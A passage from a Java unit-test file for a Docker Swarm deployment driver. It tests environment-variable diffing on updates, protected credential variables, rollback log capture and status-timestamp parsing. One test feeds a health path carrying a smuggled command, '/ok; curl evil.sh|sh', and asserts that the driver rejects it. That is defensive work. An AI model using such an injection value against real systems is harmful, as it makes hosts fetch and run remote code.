    SwarmDeploymentDriver driver =
        driver(
            (application, environmentName) -> {
              throw new ServiceExtras.Refused(
                  "the settings of " + application + " in " + environmentName + " could not be read");
            });

    cli.script("--format {{.ID}}", result(1, "no such service"));
    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.REFUSED, applied.outcome());
    assertTrue(applied.detail().contains("the settings of qits-gateway in dev"), applied.detail());
    assertTrue(cli.matching("service create").isEmpty(), "nothing was created");
  }

  /** One settings row of {@code qits-gateway} in {@code dev}, as the store holds it. */
  private static PdSetting setting(String key, String value, boolean secret) {
    PdSetting row = new PdSetting();
    row.applicationName = "qits-gateway";
    row.environmentName = "dev";
    row.settingKey = key;
    row.value = value;
    row.secret = secret;
    return row;
  }

  private SwarmDeploymentDriver settingsDriver(List<PdSetting> rows) {
    return settingsDriver(rows, Map.of());
  }

  /**
   * A driver whose extras are {@code rows} exactly as {@code SettingsExtrasSource} renders them,
   * over a boot config of {@code boot} — read per argv, so a test changes the rows between two.
   */
  private SwarmDeploymentDriver settingsDriver(List<PdSetting> rows, Map<String, String> boot) {
    Config bootConfig =
        new SmallRyeConfigBuilder()
            .withSources(new PropertiesConfigSource(boot, "boot", 260))
            .build();
    return driver(
        (application, environmentName) ->
            ExtrasSnapshot.over(
                bootConfig, SettingsExtrasSource.render(application, rows), "pd_setting"));
  }

  @Test
  void theEnvironmentIsRestatedOnAnUpdateBecauseAnAddressCanChange() {
    // A service update keeps the shape it is not asked to change — mounts and ports stay — but a
    // variable is a value rather than a shape: config naming a new address is what the next
    // deployment is supposed to carry.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.env.QITS_EVENTS_URL",
                    "http://dev-qits-events:8080",
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.mounts[0]", "volume:qits-data:/data"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertTrue(
        argv.containsAll(List.of("--env-add", "QITS_EVENTS_URL=http://dev-qits-events:8080")),
        argv.toString());
    assertTrue(argv.stream().noneMatch(argument -> argument.startsWith("--mount")));
  }

  @Test
  void anUpdateRemovesAnEnvKeyTheExtrasNoLongerState() {
    // The defect the flip's own proof found on 2026-08-17: an update only ever --env-add'ed, so an
    // entry DELETED from an application's extras stayed on the live service until somebody removed
    // the service by hand. Deleting an entry is half of what configuration-as-state is for.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.env.QITS_EVENTS_URL",
                "http://dev-qits-events:8080"));
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(0, "QITS_EVENTS_URL=http://dev-qits-events:8080\nQITS_GONE_FROM_CONFIG=stale\n"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertTrue(argv.containsAll(List.of("--env-rm", "QITS_GONE_FROM_CONFIG")), argv.toString());
    assertTrue(
        argv.containsAll(List.of("--env-add", "QITS_EVENTS_URL=http://dev-qits-events:8080")),
        argv.toString());
    assertFalse(
        argv.contains("QITS_EVENTS_URL"),
        "a key config still states is re-added, never removed: " + argv);
  }

  @Test
  void anUpdateNeverRemovesThisComponentsOwnVariablesOrAProvisionedTriple() {
    // The protected family, and it is a family rather than a list of exceptions: this component
    // writes its own six on every argv and config states none of them, so a diff against config
    // alone would remove and re-add all six on every deployment. QITS_RESOURCE_* is the seventh
    // member and is a PREFIX — ResourceProvisioning injects it from the registry row, and config
    // must not be able to delete a credential it cannot state.
    //
    // QITS_DOMAIN is in the family for the same reason and is asserted here with the driver stating
    // NO domain, deliberately: membership protects a key from removal, it does not assert that the
    // key is present. Were it outside the set, a live service carrying the domain would have it
    // env-rm'd on its next deployment by any platform that had since stopped stating one.
    //
    // OTEL_SERVICE_NAME and QUARKUS_OTEL_SERVICE_NAME (qits-2054) join the family for the same
    // reason the resource-attribute pair does: the deployer writes both on every argv, config states
    // neither, and without membership a live service's telemetry name would be env-rm'd on its next
    // deployment by any config that had never stated it — which is every file today.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(
            0,
            "QITS_ENVIRONMENT=dev\n"
                + "QITS_APPLICATION=qits-gateway\n"
                + "QITS_DOMAIN=wohlben.eu\n"
                + "OTEL_RESOURCE_ATTRIBUTES=service.version=old\n"
                + "QUARKUS_OTEL_RESOURCE_ATTRIBUTES=service.version=old\n"
                + "OTEL_SERVICE_NAME=qits-gateway\n"
                + "QUARKUS_OTEL_SERVICE_NAME=qits-gateway\n"
                + "QITS_RESOURCE_DB_URL=jdbc:postgresql://dev-qits-oci-postgresql:5432/qits_gateway\n"
                + "QITS_RESOURCE_DB_PASSWORD=0123456789abcdef\n"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertFalse(argv.contains("--env-rm"), "nothing in the protected family is removed: " + argv);
  }

  @Test
  void theStagedEnvironmentIsExactlyWhatTheUpdateArgvStatesInTheSameOrder() {
    // The settings preview's "next" half (qits-1390) must be the argv's environment and nothing
    // else, or the preview would describe a deployment that never runs.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX + "qits-gateway.env.QITS_EVENTS_URL",
                "http://dev-qits-events:8080"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");
    List<String> stated = new ArrayList<>();
    for (int i = 0; i < argv.size() - 1; i++) {
      if (argv.get(i).equals("--env-add")) {
        stated.add(argv.get(i + 1));
      }
    }

    assertEquals(stated, driver.stagedEnvironment(spec(), true));
    assertTrue(stated.contains("QITS_EVENTS_URL=http://dev-qits-events:8080"), stated.toString());
  }

  @Test
  void withoutExtrasTheStagedEnvironmentIsTheDeployersOwnAndTheSeamIsNotAsked() {
    // The preview's "next": it overlays the settings rows itself, with their secret flags, so the
    // extras seam must not be read at all.
    SwarmDeploymentDriver driver =
        driver(
            (application, environmentName) -> {
              throw new AssertionError("the extras seam was asked for " + application);
            });

    List<String> staged = driver.stagedEnvironment(spec(), false);

    assertTrue(staged.contains("QITS_APPLICATION=qits-gateway"), staged.toString());
    assertTrue(staged.stream().noneMatch(v -> v.startsWith("QITS_EVENTS_URL=")), staged.toString());
  }

  @Test
  void keptWhenUnstatedIsTheUpdatesOwnExemption() {
    SwarmDeploymentDriver driver = driver();
    for (String key :
        List.of(
            "QITS_ENVIRONMENT",
            "QITS_APPLICATION",
            "QITS_VARIANT",
            "QITS_DOMAIN",
            "OTEL_RESOURCE_ATTRIBUTES",
            "QUARKUS_OTEL_RESOURCE_ATTRIBUTES",
            "OTEL_SERVICE_NAME",
            "QUARKUS_OTEL_SERVICE_NAME",
            "QITS_RESOURCE_DB_PASSWORD")) {
      assertTrue(driver.keptWhenUnstated(key), key);
    }
    assertFalse(driver.keptWhenUnstated("QITS_EVENTS_URL"));
    assertFalse(driver.keptWhenUnstated("HAND_ADDED"));
    // A handed-over move belongs to the one update that carried it (qits-2209): the next update
    // removes it, or every later start would see a move again.
    assertFalse(driver.keptWhenUnstated("QITS_RESOURCE_DB_MOVE"));
  }

  @Test
  void aSuccessorThatMovesItsDatabasesFirstGetsTheMoveAddedToItsStartPeriod() {
    // qits-2209: the deployer's successor copies its own databases before it listens, so swarm must
    // not call it unhealthy half-way through the copy.
    DeploymentDriver.ResourceBinding moving =
        new DeploymentDriver.ResourceBinding(
            "db",
            List.of(
                new DeploymentDriver.ResourceBinding.Value("URL", "jdbc:postgresql://h:5432/qits_x"),
                new DeploymentDriver.ResourceBinding.Value("USERNAME", "qits_x"),
                new DeploymentDriver.ResourceBinding.Value("PASSWORD", "pw"),
                new DeploymentDriver.ResourceBinding.Value("MOVE", "the-step")));

    List<String> argv =
        driver()
            .buildCreateArgv(
                spec(DeploymentDriver.UpdateOrder.STOP_FIRST, List.of(moving)), "dev-qits-gateway", List.of("qits-net"));

    assertTrue(argv.containsAll(List.of("--health-start-period", "660s")), argv.toString());
    assertTrue(argv.contains("QITS_RESOURCE_DB_MOVE=the-step"), argv.toString());
    List<String> plain = driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    assertTrue(plain.containsAll(List.of("--health-start-period", "60s")), "every other start is as it was");
  }

  @Test
  void theLiveEnvironmentReadsTheSpecAndJoinsAWrappedValue() {
    SwarmDeploymentDriver driver = driver();
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT + " dev-qits-gateway",
        result(0, "A=1\nPEM=-----BEGIN\nbody\n-----END\nB=x=y\n"));
    cli.script(SwarmDeploymentDriver.SPEC_ENV_FORMAT + " dev-nothing", result(1, "no such service"));

    assertEquals(
        Optional.of(List.of("A=1", "PEM=-----BEGIN\nbody\n-----END", "B=x=y")),
        driver.liveEnvironment("dev-qits-gateway"));
    assertEquals(Optional.empty(), driver.liveEnvironment("dev-nothing"));
  }

  @Test
  void theLiveEnvironmentDropsTheCliLineBreakAfterTheTemplatesOwn() {
    // What docker really prints: println after each variable, then one more line break of its own.
    // Live, the last value came back as "qits-landing\n" and the preview called it changed.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT + " dev-qits-landing",
        result(0, "A=1\nQITS_APPLICATION=qits-landing\n\n"));

    assertEquals(
        Optional.of(List.of("A=1", "QITS_APPLICATION=qits-landing")),
        driver.liveEnvironment("dev-qits-landing"));
  }

  @Test
  void theDeployersOwnSelfUpdateKeepsTheBootstrapPairItsSettingsState() {
    // The deployer's own settings carry the bootstrap-rollback fallback BootResourceRegistration
    // reads by raw env name — QUARKUS_OIDC_CLIENT_CONFIGURATION_* — so a self-update that env-rm'd
    // them would leave a rollback with no idp pair. They survive because they ARE extras: the diff
    // removes what the settings no longer state, and the settings state these.
    SwarmDeploymentDriver driver =
        driver(
            Map.of(
                DeploymentDriver.EXTRAS_PREFIX
                    + "qits-gateway.env.QUARKUS_OIDC_CLIENT_CONFIGURATION_CLIENT_ID",
                "qits-deployments",
                DeploymentDriver.EXTRAS_PREFIX
                    + "qits-gateway.env.QUARKUS_OIDC_CLIENT_CONFIGURATION_CREDENTIALS_SECRET",
                "bootstrap-secret"));
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(
            0,
            "QUARKUS_OIDC_CLIENT_CONFIGURATION_CLIENT_ID=qits-deployments\n"
                + "QUARKUS_OIDC_CLIENT_CONFIGURATION_CREDENTIALS_SECRET=bootstrap-secret\n"
                + "QITS_PLATFORM_DEPLOYMENTS_EXTRAS_URL=http://dev-qits-configuration:8080\n"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertFalse(
        argv.contains("QUARKUS_OIDC_CLIENT_CONFIGURATION_CLIENT_ID"),
        "the deployer must never env-rm a pair its settings still state: " + argv);
    assertFalse(argv.contains("QUARKUS_OIDC_CLIENT_CONFIGURATION_CREDENTIALS_SECRET"), argv.toString());
    assertTrue(
        argv.containsAll(List.of("--env-rm", "QITS_PLATFORM_DEPLOYMENTS_EXTRAS_URL")),
        "and a retired key nothing states any more is removed: " + argv);
  }

  @Test
  void aCreateRemovesNothingBecauseThereIsNoPredecessorToDiffAgainst() {
    SwarmDeploymentDriver driver = driver();
    cli.script(SwarmDeploymentDriver.SPEC_ENV_FORMAT, result(0, "QITS_GONE_FROM_CONFIG=stale\n"));

    List<String> argv = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertFalse(argv.contains("--env-rm"), argv.toString());
    assertEquals(0, cli.count(SwarmDeploymentDriver.SPEC_ENV_FORMAT), "and nothing was asked");
  }

  @Test
  void anEnvironmentThisDeploymentCouldNotReadRemovesNothing() {
    // A deployment must not lose an application's environment because one inspect failed. The next
    // deployment asks again; a removal taken on no evidence would be a container that boots, passes
    // its gate and has lost the address it dials.
    SwarmDeploymentDriver driver = driver();
    cli.script(SwarmDeploymentDriver.SPEC_ENV_FORMAT, result(1, "no such service"));

    assertFalse(driver.buildUpdateArgv(spec(), "dev-qits-gateway").contains("--env-rm"));
  }

  @Test
  void aProvisionedResourceArrivesAsTheGenericTriple() {
    List<String> argv =
        driver()
            .buildCreateArgv(
                spec(
                    DeploymentDriver.UpdateOrder.START_FIRST,
                    List.of(
                        DeploymentDriver.ResourceBinding.postgres(
                            "read-replica",
                            "jdbc:postgresql://dev-qits-oci-postgresql:5432/qits_gateway",
                            "qits_gateway",
                            "0123456789abcdef"))),
                "dev-qits-gateway",
                List.of("qits-net"));

    assertTrue(
        argv.contains(
            "QITS_RESOURCE_READ_REPLICA_URL=jdbc:postgresql://dev-qits-oci-postgresql:5432/qits_gateway"),
        argv.toString());
    assertTrue(argv.contains("QITS_RESOURCE_READ_REPLICA_USERNAME=qits_gateway"));
    assertTrue(argv.contains("QITS_RESOURCE_READ_REPLICA_PASSWORD=0123456789abcdef"));
  }

  @Test
  void anIdpClientResourceArrivesAsItsOwnThreeVariables() {
    // The second resource type's shape: URL / CLIENT_ID / CLIENT_SECRET rather than postgres'
    // URL / USERNAME / PASSWORD — the same loop, a different ordered list of suffixes.
    List<String> argv =
        driver()
            .buildCreateArgv(
                spec(
                    DeploymentDriver.UpdateOrder.START_FIRST,
                    List.of(
                        DeploymentDriver.ResourceBinding.idp(
                            "idp",
                            "http://qits-platform-idp:8080/idp",
                            "dev-qits-gateway",
                            "an-idp-issued-secret"))),
                "dev-qits-gateway",
                List.of("qits-net"));

    assertTrue(argv.contains("QITS_RESOURCE_IDP_URL=http://qits-platform-idp:8080/idp"), argv.toString());
    assertTrue(argv.contains("QITS_RESOURCE_IDP_CLIENT_ID=dev-qits-gateway"), argv.toString());
    assertTrue(argv.contains("QITS_RESOURCE_IDP_CLIENT_SECRET=an-idp-issued-secret"), argv.toString());
    assertFalse(argv.contains("QITS_RESOURCE_IDP_USERNAME=dev-qits-gateway"), "not the postgres shape");
  }

  @Test
  void anUpdateNeverRemovesAProvisionedIdpClientTriple() {
    // QITS_RESOURCE_* is a prefix, not a list of three names — the idp shape is covered by the
    // exact guard the postgres triple is, and this pins it under its own keys rather than trusting
    // that the prefix test above generalises.
    SwarmDeploymentDriver driver = driver();
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(
            0,
            "QITS_ENVIRONMENT=dev\n"
                + "QITS_APPLICATION=qits-gateway\n"
                + "QITS_RESOURCE_IDP_URL=http://qits-platform-idp:8080/idp\n"
                + "QITS_RESOURCE_IDP_CLIENT_ID=dev-qits-gateway\n"
                + "QITS_RESOURCE_IDP_CLIENT_SECRET=an-idp-issued-secret\n"));

    List<String> argv = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

    assertFalse(argv.contains("--env-rm"), "the idp triple is never removed: " + argv);
  }

  @Test
  void aHostileHealthPathCannotReachTheShellString() {
    // The belt at the argv, and the reason is that this is the one value interpolated
    // into a string a shell inside the container runs.
    DeploymentDriver.ServiceSpec hostile =
        new DeploymentDriver.ServiceSpec(
            "env-id",
            "dev",
            "app-id",
            "qits-gateway",
            "dep-id",
            "abc1234",
            VERSION,
            "qits-pd-dev-qits-gateway-dep",
            "dev-qits-gateway",
            List.of("qits-net"),
            IMAGE,
            "/ok; curl evil.sh|sh",
            null,
            true,
            DeploymentDriver.UpdateOrder.START_FIRST,
            DeploymentDriver.PublishMode.HOST,
            List.of(),
            List.of());

    SwarmDeploymentDriver driver = driver();
    assertThrows(
        BadRequestException.class,
        () -> driver.buildCreateArgv(hostile, "dev-qits-gateway", List.of("qits-net")));
  }

  @Test
  void aCompletedUpdateIsAConvergedDeployment() {
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus",
        result(0, "updating|" + stamp(ISSUED) + "|update in progress"),
        result(0, "completed|" + stamp(ISSUED) + "|"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.CONVERGED, converged.outcome());
    // Nothing for the caller to reap: a replace is in place, so the predecessor IS this service.
    assertEquals(List.of(), converged.retired());
  }

  @Test
  void aRollbackIsAFailedDeploymentWithSwarmsOwnMessageOnIt() {
    // The measured failure path: under start-first the predecessor kept serving for the whole
    // window while the unhealthy successor sat in Starting, and swarm reverted the spec by itself.
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus", result(0, "rollback_completed|" + stamp(ISSUED) + "|rollback completed"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.ROLLED_BACK, converged.outcome());
    assertTrue(converged.detail().contains("rollback completed"), converged.detail());
    assertFalse(converged.converged());
  }

  @Test
  void aRollbackCarriesTheTasksAndTheLogTailBecauseTheRowIsAllAnybodyGets() {
    // The 2026-09-14 dev-qits-projects rollback could not be diagnosed at all: swarm had already
    // reverted the spec, the failed task was gone with its logs, and the row said only that
    // something had failed. The arm captures the same two things the timeout arm always did.
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus",
        result(0, "rollback_completed|" + stamp(ISSUED) + "|update rolled back due to failure"));
    cli.script("service ps", result(0, "dev-qits-gateway.1  Failed 2 seconds ago  task: non-zero"));
    cli.script("service logs", result(0, "Failed to fetch JWKS from the idp\n"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.ROLLED_BACK, converged.outcome());
    assertTrue(
        converged.detail().contains("update rolled back due to failure"), converged.detail());
    assertTrue(converged.detail().contains("Failed 2 seconds ago"), converged.detail());
    assertTrue(
        converged.detail().contains("Failed to fetch JWKS from the idp"), converged.detail());
    // Bounded by the tail the log capture asks for, not by a cap this arm invented.
    assertTrue(
        cli.matching("service logs").containsAll(List.of("--tail", "200")), cli.calls.toString());
  }

  @Test
  void aRollbackNamesTheFailedTaskWithItsOwnLogsBeforeTheServiceWideTail() {
    // The qits-containers 2026.1026.210534 rollback: the service-wide tail was all predecessor (a
    // long-running task out-talks one that exits in half a second) and the failed task's own line
    // was nowhere in the row. The failed task of the deployed image is asked for its own logs, and
    // that section comes before the service-wide tail so any cut takes the tail first.
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus",
        result(0, "rollback_completed|" + stamp(ISSUED) + "|update rolled back due to failure"));
    cli.script(
        "--format " + SwarmDeploymentDriver.TASK_EVIDENCE_FORMAT,
        result(
            0,
            "gkt59599k24s|"
                + IMAGE
                + "@sha256:0123abcd|Shutdown|Failed 3 seconds ago|task: non-zero exit (1)\n"
                + "pred0000task|qits-platform-artifacts:8080/qits/qits-gateway:prev999"
                + "|Running|Running 2 hours ago|\n"));
    cli.script("service logs --tail 100 gkt59599k24s", result(0, "boom: cannot bind\n"));
    cli.script(
        "service logs --tail 200 dev-qits-gateway",
        result(0, "predecessor chatter\n".repeat(500)));
    cli.script("service ps", result(0, "dev-qits-gateway.1  Failed 3 seconds ago  task: non-zero"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.ROLLED_BACK, converged.outcome());
    String detail = converged.detail();
    int failedLine = detail.indexOf("boom: cannot bind");
    int serviceTail = detail.indexOf("predecessor chatter");
    assertTrue(failedLine >= 0, detail);
    assertTrue(detail.contains("gkt59599k24s"), detail);
    assertTrue(detail.contains("task: non-zero exit (1)"), detail);
    assertTrue(serviceTail > failedLine, "the failed task's evidence comes first: " + detail);
    assertTrue(
        detail.indexOf("Failed 3 seconds ago  task") > failedLine,
        "the ps table follows the failed tasks: " + detail);
    // The predecessor is not a failed task of this deployment, so nothing asks for its own logs.
    assertEquals(0, cli.count("service logs --tail 100 pred0000task"), cli.calls.toString());
  }

  @Test
  void theFailedTasksAreTheDeployedImagesNotRunningOnesNewestFirstAndAtMostThree() {
    String image = "registry:8080/qits/app:new";
    List<SwarmDeploymentDriver.TaskRow> rows =
        SwarmDeploymentDriver.taskRows(
            String.join(
                "\n",
                "t1|registry:8080/qits/app:old|Running|Running 2 hours ago|",
                "t2|" + image + "@sha256:aa|Shutdown|Failed 1 second ago|exit 1",
                "t3|" + image + "|Shutdown|Shutdown 5 seconds ago|",
                "t4|" + image + "|Shutdown|Failed 9 seconds ago|a | pipe in it",
                "t5|" + image + "|Shutdown|Failed 12 seconds ago|exit 1",
                "t6|registry:8080/qits/app:older|Shutdown|Shutdown 3 days ago|",
                "not a task row"));

    List<SwarmDeploymentDriver.TaskRow> known = SwarmDeploymentDriver.failedTasks(rows, image);
    assertEquals(
        List.of("t2", "t3", "t4"), known.stream().map(SwarmDeploymentDriver.TaskRow::id).toList());
    assertEquals("a | pipe in it", known.get(2).error());

    // Without the deployed image: not running, and not the image a running task runs.
    List<SwarmDeploymentDriver.TaskRow> unknown = SwarmDeploymentDriver.failedTasks(rows, null);
    assertEquals(
        List.of("t2", "t3", "t4"),
        unknown.stream().map(SwarmDeploymentDriver.TaskRow::id).toList());
    assertTrue(
        SwarmDeploymentDriver.failedTasks(
                SwarmDeploymentDriver.taskRows("t1|x:1|Running|Running now|"), null)
            .isEmpty());
  }

  @Test
  void aPausedUpdateIsAFailureRatherThanSomethingToKeepWaitingOn() {
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus", result(0, "paused|" + stamp(ISSUED) + "|update paused due to failure"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.FAILED, converged.outcome());
    assertTrue(converged.detail().contains("update paused"), converged.detail());
  }

  @Test
  void thePreviousUpdatesVerdictIsNotThisDeploymentsVerdict() {
    // The live defect, in one test. qits-docs had a `completed` from an earlier cutover, and
    // `service update --detach` returns before the daemon has replaced the field — so the first
    // poll answered "completed" 43ms after the update was issued and the deployer wrote the row
    // ACTIVE while swarm was still rolling the successor back. StartedAt is what tells the two
    // updates apart.
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus",
        result(0, "completed|" + stamp(ISSUED.minusSeconds(3600)) + "|update completed"),
        result(0, "rollback_completed|" + stamp(ISSUED.plusMillis(120)) + "|rollback completed"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.ROLLED_BACK, converged.outcome());
    assertTrue(converged.detail().contains("rollback completed"), converged.detail());
  }

  @Test
  void aVerdictStampedAfterTheUpdateWasIssuedIsThisDeploymentsOwn() {
    // The other half: waiting through a stale status must still end in the real answer, or the fix
    // would have turned every second deployment into a timeout.
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus",
        result(0, "completed|" + stamp(ISSUED.minusSeconds(3600)) + "|update completed"),
        result(0, "completed|" + stamp(ISSUED.plusMillis(120)) + "|update completed"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ofSeconds(30));

    assertEquals(DeploymentDriver.ConvergenceOutcome.CONVERGED, converged.outcome());
  }

  @Test
  void anUpdateWhoseStatusNeverArrivesFailsAtTheDeadlineRatherThanReadingTheTasks() {
    // Swarm clears UpdateStatus while it takes the update in, and the task check is no answer
    // there: under start-first the PREDECESSOR is still Running, so falling through to it would
    // declare the deployment being replaced a success. The deadline is what ends this.
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(".UpdateStatus", result(0, "||"));
    cli.script("service ps", result(0, "Running 4 minutes ago"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ZERO);

    assertEquals(DeploymentDriver.ConvergenceOutcome.FAILED, converged.outcome());
    assertTrue(converged.detail().contains("not started yet"), converged.detail());
  }

  /**
   * An update issued while the live service stands at 0 desired replicas — a database move's stop
   * (qits-2228). Swarm's updater has no slot to roll, so it never writes an UpdateStatus.
   */
  private SwarmDeploymentDriver driverThatUpdatedAServiceAtZero() {
    SwarmDeploymentDriver driver = driver();
    driver.clock = Clock.fixed(ISSUED, ZoneOffset.UTC);
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(".Spec.Mode.Replicated", result(0, "0"));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(spec()).outcome());
    return driver;
  }

  @Test
  void anUpdateOfAServiceAMoveStoppedConvergesByItsRunningTaskAtTheNewImage() {
    // qits-2234, live on 2026-11-14: dev-qits-maintenance, scaled to 0 by its database move, was
    // updated to the new image with its replica restored, ran healthy at once, and the deployment
    // still failed after 180 s on "not started yet (no update status)". With no predecessor task
    // there is nothing for the task check to mistake for the successor.
    SwarmDeploymentDriver driver = driverThatUpdatedAServiceAtZero();
    cli.script(".UpdateStatus", result(0, "||"));
    cli.script(
        "service ps",
        result(0, "newtask1|" + IMAGE + "@sha256:aa|Running|Running 20 seconds ago|"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ZERO);

    assertEquals(
        DeploymentDriver.ConvergenceOutcome.CONVERGED, converged.outcome(), converged.detail());
    assertTrue(
        String.join(" ", cli.matching("service ps")).contains("desired-state=running"),
        "only the tasks swarm wants running count: " + cli.calls);
  }

  @Test
  void anUpdateOfAServiceAMoveStoppedStillFailsWithNoHealthyTaskOfTheNewImage() {
    // The other half: the fallback reads the new image's RUNNING task, not any task. One still
    // starting (its healthcheck not passed) or one of another image is not this deployment serving.
    SwarmDeploymentDriver driver = driverThatUpdatedAServiceAtZero();
    cli.script(".UpdateStatus", result(0, "||"));
    cli.script(
        "service ps",
        result(
            0,
            "newtask1|" + IMAGE + "|Running|Starting 20 seconds ago|\n"
                + "oldtask1|qits-platform-artifacts:8080/qits/qits-gateway:old|Running|Running 1"
                + " hour ago|"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ZERO);

    assertEquals(DeploymentDriver.ConvergenceOutcome.FAILED, converged.outcome());
    assertTrue(converged.detail().contains("no update status"), converged.detail());
  }

  @Test
  void anUpdateOfAServiceThatWasRunningNeverConvergesOnTheTasks() {
    // The fallback is for a service that stood at 0 alone. One standing at 1 keeps the rule above:
    // its predecessor at the same image (a config-only redeploy) is Running, and is not a verdict.
    SwarmDeploymentDriver driver = driver();
    driver.clock = Clock.fixed(ISSUED, ZoneOffset.UTC);
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(".Spec.Mode.Replicated", result(0, "1"));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(spec()).outcome());
    cli.script(".UpdateStatus", result(0, "||"));
    cli.script(
        "service ps", result(0, "predtask|" + IMAGE + "|Running|Running 1 hour ago|"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ZERO);

    assertEquals(DeploymentDriver.ConvergenceOutcome.FAILED, converged.outcome());
    assertTrue(converged.detail().contains("not started yet"), converged.detail());
  }

  @Test
  void theSkewToleranceIsFiveSecondsAndItIsAnEdgeRatherThanAFeeling() {
    // The daemon stamps StartedAt after the CLI returned, so only a clock disagreement can make
    // this deployment's own status look earlier than its issue instant. Five seconds is above any
    // such skew and far below the distance to the previous cutover.
    SwarmDeploymentDriver inside = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus", result(0, "completed|" + stamp(ISSUED.minusSeconds(5)) + "|done"));

    assertEquals(
        DeploymentDriver.ConvergenceOutcome.CONVERGED,
        inside.awaitConverged("dev-qits-gateway", Duration.ZERO).outcome());

    SwarmDeploymentDriver outside = driverThatIssuedAnUpdate();
    cli.script(
        ".UpdateStatus", result(0, "completed|" + stamp(ISSUED.minusSeconds(6)) + "|done"));

    DeploymentDriver.Convergence stale =
        outside.awaitConverged("dev-qits-gateway", Duration.ZERO);
    assertEquals(DeploymentDriver.ConvergenceOutcome.FAILED, stale.outcome());
    assertTrue(stale.detail().contains("earlier update"), stale.detail());
  }

  @Test
  void aStampThisCannotReadIsPendingRatherThanAVerdictOrACrash() {
    // Docker's wording is not an API. An unreadable stamp cannot be matched, so it cannot be
    // believed — and the raw text goes into the timeout, which is what makes the next one findable.
    SwarmDeploymentDriver driver = driverThatIssuedAnUpdate();
    cli.script(".UpdateStatus", result(0, "completed|<nil>|update completed"));

    DeploymentDriver.Convergence converged =
        driver.awaitConverged("dev-qits-gateway", Duration.ZERO);

    assertEquals(DeploymentDriver.ConvergenceOutcome.FAILED, converged.outcome());
    assertTrue(converged.detail().contains("<nil>"), converged.detail());
  }

  @Test
  void bothOfDockersTimestampSpellingsAreReadAndNothingElseIs() {
    // Measured on docker 29.7.2: `service inspect --format` prints Go's own time.Time.String(),
    // while the JSON body of the same inspect says RFC3339. Both are docker's, so both parse.
    Instant expected = Instant.parse("2026-08-13T10:21:12.655795838Z");
    assertEquals(
        expected, SwarmDeploymentDriver.parseStartedAt("2026-08-13 10:21:12.655795838 +0000 UTC"));
    assertEquals(
        expected, SwarmDeploymentDriver.parseStartedAt("2026-08-13T10:21:12.655795838Z"));
    assertEquals(
        expected, SwarmDeploymentDriver.parseStartedAt("2026-08-13 12:21:12.655795838 +0200 CEST"));
    assertNull(SwarmDeploymentDriver.parseStartedAt("<nil>"));
